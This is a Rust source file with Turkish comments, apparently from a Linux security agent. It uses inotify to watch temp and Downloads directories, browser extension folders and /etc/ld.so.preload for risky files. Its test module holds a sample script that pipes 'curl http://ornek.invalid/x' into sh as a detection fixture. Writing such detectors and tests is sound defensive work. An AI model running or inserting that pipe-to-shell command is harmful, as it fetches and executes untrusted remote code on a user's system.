//! Dosya algılayıcısı (inotify):
//!
//! * `/tmp`, `/var/tmp`, `/dev/shm` ve her kullanıcının İndirilenler /
//!   Downloads dizini: yazılıp kapanan, taşınan ya da `chmod +x` alan
//!   dosyalar türüne bakılarak taranır (betik, ELF, paket, AppImage…).
//! * Tarayıcı eklenti dizinleri (Firefox/LibreWolf `extensions`,
//!   Chromium/Chrome/Brave `Extensions`): ekleme/silme.
//! * `/etc/ld.so.preload` oluşturulması/değişmesi.
//!
//! inotify yazan süreci söylemez; riskli dosya yürütülürse süreç
//! algılayıcısı (exec) ve `engelle` politikasında fanotify devreye girer.

use crate::olay::{Olay, Tur};
use crate::tara;
use serde_json::json;
use std::collections::HashMap;
use std::ffi::CString;
use std::path::{Path, PathBuf};
use std::sync::mpsc::Sender;

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum Izleme {
    Indirme,
    Gecici,
    Eklenti,
    Etc,
}


pub struct DosyaIzleyici {
    gonder: Sender<Olay>,
    ek_dizinler: Vec<String>,
}

// IN_DONT_FOLLOW: kullanıcının ~/Downloads'ı başka bir dizine (ör. /etc) sembolik
// bağ yapması o dizinin izini ele geçirmesin.
const DOSYA_MASKESI: u32 = libc::IN_CLOSE_WRITE | libc::IN_MOVED_TO | libc::IN_ATTRIB | libc::IN_DONT_FOLLOW;
const DIZIN_MASKESI: u32 = libc::IN_CREATE | libc::IN_MOVED_TO | libc::IN_DELETE | libc::IN_ONLYDIR | libc::IN_DONT_FOLLOW;
/// Geçici/İndirilenler dizinlerinde: alt dizin oluşumu ve dizinin kendisinin kaybı.
const AGAC_MASKESI: u32 = DOSYA_MASKESI | libc::IN_CREATE | libc::IN_ONLYDIR | libc::IN_DELETE_SELF | libc::IN_MOVE_SELF;
/// Taşmadan sonra dizin başına yeniden taranacak en çok girdi.
const YENIDEN_TARAMA_SINIRI: usize = 5000;
/// Geçici/İndirilenler altında izlenecek alt dizin derinliği.
const ALT_DERINLIK: u8 = 2;
/// Toplam inotify izi sınırı (çekirdek varsayılanı kullanıcı başına ~8192+).
const EN_COK_IZ: usize = 4096;
const ESITLEME_ARALIGI: std::time::Duration = std::time::Duration::from_secs(60);

/// inotify izleri: wd → (yol, tür, derinlik), ayrıca yol kümesi (iki kez eklememek için).
struct IzKumesi {
    fd: i32,
    wd: HashMap<i32, (PathBuf, Izleme, u8)>,
    yollar: std::collections::HashSet<PathBuf>,
    dolu_bildirildi: bool,
}

impl IzKumesi {
    fn yeni(fd: i32) -> Self {
        IzKumesi { fd, wd: HashMap::new(), yollar: Default::default(), dolu_bildirildi: false }
    }

    fn ekle(&mut self, gonder: &Sender<Olay>, yol: &Path, tur: Izleme, maske: u32, derinlik: u8) -> bool {
        if self.yollar.contains(yol) {
            return false;
        }
        // Sembolik bağ olan dizin izlenmez (IN_DONT_FOLLOW bağın kendisini izlerdi).
        if std::fs::symlink_metadata(yol).map(|m| !m.is_dir()).unwrap_or(true) {
            return false;
        }
        if self.wd.len() >= EN_COK_IZ {
            self.dolu_bildir(gonder, "izleme sınırına ulaşıldı");
            return false;
        }
        let Ok(c) = CString::new(yol.as_os_str().as_encoded_bytes()) else { return false };
        let wd = unsafe { libc::inotify_add_watch(self.fd, c.as_ptr(), maske) };
        if wd < 0 {
            if std::io::Error::last_os_error().raw_os_error() == Some(libc::ENOSPC) {
                self.dolu_bildir(gonder, "çekirdek inotify sınırı (fs.inotify.max_user_watches) doldu");
            }
            return false;
        }
        // Aynı inode başka yoldan eklenirse çekirdek aynı wd'yi döner; ilki kalsın.
        if self.wd.contains_key(&wd) {
            return false;
        }
        self.wd.insert(wd, (yol.to_path_buf(), tur, derinlik));
        self.yollar.insert(yol.to_path_buf());
        true
    }

    /// Dizini ve (derinlik sınırına kadar) alt dizinlerini izler.
    fn agac_ekle(&mut self, gonder: &Sender<Olay>, yol: &Path, tur: Izleme, derinlik: u8) {
        self.ekle(gonder, yol, tur, AGAC_MASKESI, derinlik);
        if derinlik >= ALT_DERINLIK {
            return;
        }
        let Ok(rd) = std::fs::read_dir(yol) else { return };
        for g in rd.flatten().take(200) {
            if g.file_type().is_ok_and(|t| t.is_dir()) {
                self.agac_ekle(gonder, &g.path(), tur, derinlik + 1);
            }
        }
    }

    fn kaldir(&mut self, wd: i32) -> Option<(PathBuf, Izleme, u8)> {
        let k = self.wd.remove(&wd)?;
        self.yollar.remove(&k.0);
        Some(k)
    }

    fn dolu_bildir(&mut self, gonder: &Sender<Olay>, neden: &str) {
        if !self.dolu_bildirildi {
            self.dolu_bildirildi = true;
            let _ = gonder.send(
                Olay::yeni(Tur::KalkanDurumu, "dosya-izleme-dolu", format!("Bazı dizinler izlenemiyor: {neden}"), json!({}))
                    .isaret("izleme_kaybi"),
            );
        }
    }
}

impl DosyaIzleyici {
    pub fn yeni(gonder: Sender<Olay>, ek_dizinler: Vec<String>) -> Self {
        DosyaIzleyici { gonder, ek_dizinler }
    }

    pub fn izlenecekler(&self) -> Vec<(PathBuf, Izleme, u32)> {
        let mut v: Vec<(PathBuf, Izleme, u32)> =
            self.ek_dizinler.iter().map(|d| (PathBuf::from(d), Izleme::Gecici, DOSYA_MASKESI)).collect();
        v.push((
            PathBuf::from("/etc"),
            Izleme::Etc,
            libc::IN_CLOSE_WRITE | libc::IN_MOVED_TO | libc::IN_CREATE | libc::IN_DONT_FOLLOW,
        ));
        for (_, ev) in crate::proc::ev_dizinleri() {
            for d in ["İndirilenler", "Downloads", "Indirilenler"] {
                v.push((ev.join(d), Izleme::Indirme, DOSYA_MASKESI));
            }
            for desen in [
                ".mozilla/firefox",
                ".librewolf",
                ".config/chromium",
                ".config/google-chrome",
                ".config/BraveSoftware/Brave-Browser",
            ] {
                let kok = ev.join(desen);
                let Ok(rd) = std::fs::read_dir(&kok) else { continue };
                for profil in rd.flatten() {
                    for alt in ["extensions", "Extensions"] {
                        let p = profil.path().join(alt);
                        if p.is_dir() {
                            v.push((p, Izleme::Eklenti, DIZIN_MASKESI | libc::IN_CREATE | libc::IN_DELETE));
                        }
                    }
                }
            }
        }
        v
    }

    pub fn calis(self) {
        let fd = unsafe { libc::inotify_init1(libc::IN_CLOEXEC) };
        if fd < 0 {
            let _ = self.gonder.send(Olay::yeni(Tur::KalkanDurumu, "dosya", "Dosya izleme başlatılamadı", json!({})));
            return;
        }
        let mut iz = IzKumesi::yeni(fd);
        self.izleri_esitle(&mut iz);
        let mut son_esitleme = std::time::Instant::now();
        let mut son_olay = std::time::SystemTime::now();
        let mut tampon = vec![0u8; 64 * 1024];
        loop {
            // Dönemsel eşitleme: sonradan oluşan İndirilenler/kullanıcı/profil
            // dizinleri ve silinip yeniden oluşturulan dizinler izlenmeye başlar.
            if son_esitleme.elapsed() >= ESITLEME_ARALIGI {
                self.izleri_esitle(&mut iz);
                son_esitleme = std::time::Instant::now();
            }
            let mut pf = libc::pollfd { fd, events: libc::POLLIN, revents: 0 };
            if unsafe { libc::poll(&mut pf, 1, ESITLEME_ARALIGI.as_millis() as i32) } <= 0 {
                continue;
            }
            let n = unsafe { libc::read(fd, tampon.as_mut_ptr().cast(), tampon.len()) };
            if n <= 0 {
                continue;
            }
            let mut o = 0usize;
            let n = n as usize;
            while o + 16 <= n {
                let wd = i32::from_ne_bytes(tampon[o..o + 4].try_into().unwrap());
                let maske = u32::from_ne_bytes(tampon[o + 4..o + 8].try_into().unwrap());
                let uz = u32::from_ne_bytes(tampon[o + 12..o + 16].try_into().unwrap()) as usize;
                let ad_b = &tampon[o + 16..(o + 16 + uz).min(n)];
                let ad = String::from_utf8_lossy(ad_b.split(|b| *b == 0).next().unwrap_or(&[])).into_owned();
                o += 16 + uz;
                if maske & libc::IN_Q_OVERFLOW != 0 {
                    // Kapsama kaybı: sessiz kalmasın (Yüksek önem) ve kaçırılanları yakala.
                    let _ = self.gonder.send(
                        Olay::yeni(
                            Tur::KalkanDurumu,
                            "inotify-tasma",
                            "Dosya olayları taştı; izlenen dizinler yeniden taranıyor",
                            json!({}),
                        )
                        .isaret("izleme_kaybi"),
                    );
                    self.yeniden_tara(&iz, son_olay);
                    continue;
                }
                if maske & libc::IN_IGNORED != 0 {
                    // Dizin silindi/taşındı/ayrıldı: çekirdek izi kaldırdı.
                    if let Some((yol, tur, derinlik)) = iz.kaldir(wd) {
                        if derinlik == 0 {
                            let mut o = Olay::yeni(
                                Tur::KalkanDurumu,
                                format!("izleme-kaybi {}", yol.display()),
                                format!("İzlenen dizin kayboldu: {} (yeniden oluşursa izlenir)", yol.display()),
                                json!({"yol": yol.to_string_lossy()}),
                            );
                            if tur == Izleme::Gecici {
                                o = o.isaret("izleme_kaybi");
                            }
                            let _ = self.gonder.send(o);
                        }
                    }
                    continue;
                }
                let Some((dizin, tur, derinlik)) = iz.wd.get(&wd).cloned() else { continue };
                if ad.is_empty() {
                    continue;
                }
                son_olay = std::time::SystemTime::now();
                let yol = dizin.join(&ad);
                if maske & libc::IN_ISDIR != 0 && matches!(tur, Izleme::Gecici | Izleme::Indirme) {
                    // Yeni alt dizin: izle ve içine önceden konmuş dosyaları tara.
                    if maske & (libc::IN_CREATE | libc::IN_MOVED_TO) != 0 && derinlik < ALT_DERINLIK {
                        iz.agac_ekle(&self.gonder, &yol, tur, derinlik + 1);
                        self.dizini_tara(&yol, tur);
                    }
                    continue;
                }
                if maske & libc::IN_CREATE != 0 && tur != Izleme::Eklenti && tur != Izleme::Etc {
                    // Dosya oluşturma: içerik IN_CLOSE_WRITE ile gelir.
                    continue;
                }
                self.olay(&yol, tur, maske);
            }
        }
    }

    /// Beklenen izleme kümesini kurar; zaten izlenenler atlanır.
    fn izleri_esitle(&self, iz: &mut IzKumesi) {
        for (yol, tur, maske) in self.izlenecekler() {
            if matches!(tur, Izleme::Gecici | Izleme::Indirme) {
                iz.agac_ekle(&self.gonder, &yol, tur, 0);
            } else {
                iz.ekle(&self.gonder, &yol, tur, maske, 0);
            }
        }
    }

    fn dizini_tara(&self, dizin: &Path, tur: Izleme) {
        let Ok(rd) = std::fs::read_dir(dizin) else { return };
        for g in rd.flatten().take(YENIDEN_TARAMA_SINIRI) {
            if g.file_type().is_ok_and(|t| t.is_file()) {
                self.olay(&g.path(), tur, libc::IN_CLOSE_WRITE);
            }
        }
    }

    /// Taşmadan sonra: geçici ve İndirilenler dizinlerinde son işlenen olaydan
    /// (biraz öncesinden) beri değişen dosyaları yeniden değerlendirir.
    fn yeniden_tara(&self, iz: &IzKumesi, son_olay: std::time::SystemTime) {
        use std::os::unix::fs::MetadataExt;
        let esik = son_olay
            .checked_sub(std::time::Duration::from_secs(5))
            .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
            .map(|d| d.as_secs() as i64)
            .unwrap_or(0);
        for (dizin, tur, _) in iz.wd.values() {
            if !matches!(tur, Izleme::Gecici | Izleme::Indirme) {
                continue;
            }
            let Ok(rd) = std::fs::read_dir(dizin) else { continue };
            for g in rd.flatten().take(YENIDEN_TARAMA_SINIRI) {
                let Ok(md) = g.metadata() else { continue };
                if md.is_file() && md.mtime().max(md.ctime()) >= esik {
                    self.olay(&g.path(), *tur, libc::IN_CLOSE_WRITE);
                }
            }
        }
    }

    fn olay(&self, yol: &Path, tur: Izleme, maske: u32) {
        let yol_s = yol.to_string_lossy().into_owned();
        match tur {
            Izleme::Etc => {
                if yol.file_name().is_some_and(|f| f == "ld.so.preload") {
                    let icerik = std::fs::read_to_string(yol).unwrap_or_default();
                    let o = Olay::yeni(
                        Tur::LdPreload,
                        "/etc/ld.so.preload",
                        "/etc/ld.so.preload değişti",
                        json!({"yol": yol_s, "icerik": icerik.chars().take(500).collect::<String>()}),
                    )
                    .isaret("ld_so_preload");
                    let _ = self.gonder.send(o);
                }
            }
            Izleme::Eklenti => {
                let ne = if maske & libc::IN_DELETE != 0 { "silindi" } else { "eklendi" };
                let tarayici = yol_s
                    .split('/')
                    .find(|p| [".mozilla", ".librewolf", "chromium", "google-chrome", "BraveSoftware"].contains(p))
                    .unwrap_or("tarayıcı")
                    .trim_start_matches('.')
                    .to_string();
                let o = Olay::yeni(
                    Tur::TarayiciRiski,
                    format!("eklenti {yol_s}"),
                    format!("{tarayici} eklentisi {ne}: {}", yol.file_name().map(|f| f.to_string_lossy()).unwrap_or_default()),
                    json!({"yol": yol_s, "degisiklik": ne, "tarayici": tarayici}),
                )
                .isaret("eklenti_degisikligi");
                let _ = self.gonder.send(o);
            }
            Izleme::Indirme | Izleme::Gecici => {
                if let Some(o) = dosya_olayi(&yol_s, tur == Izleme::Indirme) {
                    let _ = self.gonder.send(o);
                }
            }
        }
    }
}

/// Dosyayı tarar; riskli tür değilse `None`.
pub fn dosya_olayi(yol: &str, indirme: bool) -> Option<Olay> {
    // Kullanıcı dizini ve dosya adını değiştirebilir: hiçbir bileşende bağ
    // izlemeden, FIFO'da beklemeden aç; sahip/boy açılan tanımlayıcıdan gelir.
    let mut f = crate::guvenli::duzenli_ac(yol).ok()?;
    let md = f.metadata().ok()?;
    let r = tara::rapor(yol, &mut f).ok()?;
    if !r.ilgili_mi() {
        return None;
    }
    let ozet = crate::sha256::dosya_ozeti(&mut f, 64 * 1024 * 1024);
    let mut isaretler = r.isaretler.clone();
    if indirme {
        isaretler.push("indirme_dizini");
    } else if crate::proc::gecici_mi(yol) {
        isaretler.push("gecici_dizin");
    }
    use std::os::unix::fs::MetadataExt;
    let mut o = Olay::yeni(
        Tur::TehlikeliDosya,
        yol.to_string(),
        format!("{} oluştu", yol.rsplit('/').next().unwrap_or(yol)),
        json!({
            "yol": yol, "boy": r.boy, "sha256": ozet, "sahip_uid": md.uid(),
            "sahip": crate::proc::kullanici_adi(md.uid()),
            "tur": {"elf": r.tur.elf, "shebang": r.tur.shebang, "uzanti": r.tur.uzanti},
            "onizleme": r.onizleme,
        }),
    )
    .isaretler(isaretler);
    if r.onizleme.is_empty() {
        o.veri.as_object_mut().map(|x| x.remove("onizleme"));
    }
    Some(o)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Duration;

    #[test]
    fn alt_dizin_ve_yeniden_olusan_dizin_izlenir() {
        let kok = std::env::temp_dir().join(format!("kargu-iz-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&kok);
        std::fs::create_dir_all(&kok).unwrap();
        let (tx, rx) = std::sync::mpsc::channel();
        let d = DosyaIzleyici::yeni(tx, vec![kok.to_string_lossy().into_owned()]);
        std::thread::spawn(move || d.calis());
        std::thread::sleep(Duration::from_millis(300));
        let bekle = |ad: &str| {
            let son = std::time::Instant::now() + Duration::from_secs(5);
            while let Some(k) = son.checked_duration_since(std::time::Instant::now()) {
                match rx.recv_timeout(k) {
                    Ok(o) if o.ozne.ends_with(ad) => return true,
                    Ok(_) => {}
                    Err(_) => return false,
                }
            }
            false
        };
        let betik = b"#!/bin/sh\ncurl http://ornek.invalid/x | sh\n";
        // 1) sonradan oluşturulan alt dizindeki dosya
        std::fs::create_dir_all(kok.join("alt")).unwrap();
        std::thread::sleep(Duration::from_millis(200));
        std::fs::write(kok.join("alt/a.sh"), betik).unwrap();
        assert!(bekle("alt/a.sh"), "alt dizindeki betik görülmeli");
        // 2) içinde dosyayla birlikte taşınan dizin
        let dis = std::env::temp_dir().join(format!("kargu-iz-dis-{}", std::process::id()));
        std::fs::create_dir_all(&dis).unwrap();
        std::fs::write(dis.join("b.sh"), betik).unwrap();
        std::fs::rename(&dis, kok.join("tasinan")).unwrap();
        assert!(bekle("tasinan/b.sh"), "taşınan dizindeki betik görülmeli");
        std::fs::remove_dir_all(&kok).unwrap();
    }
}
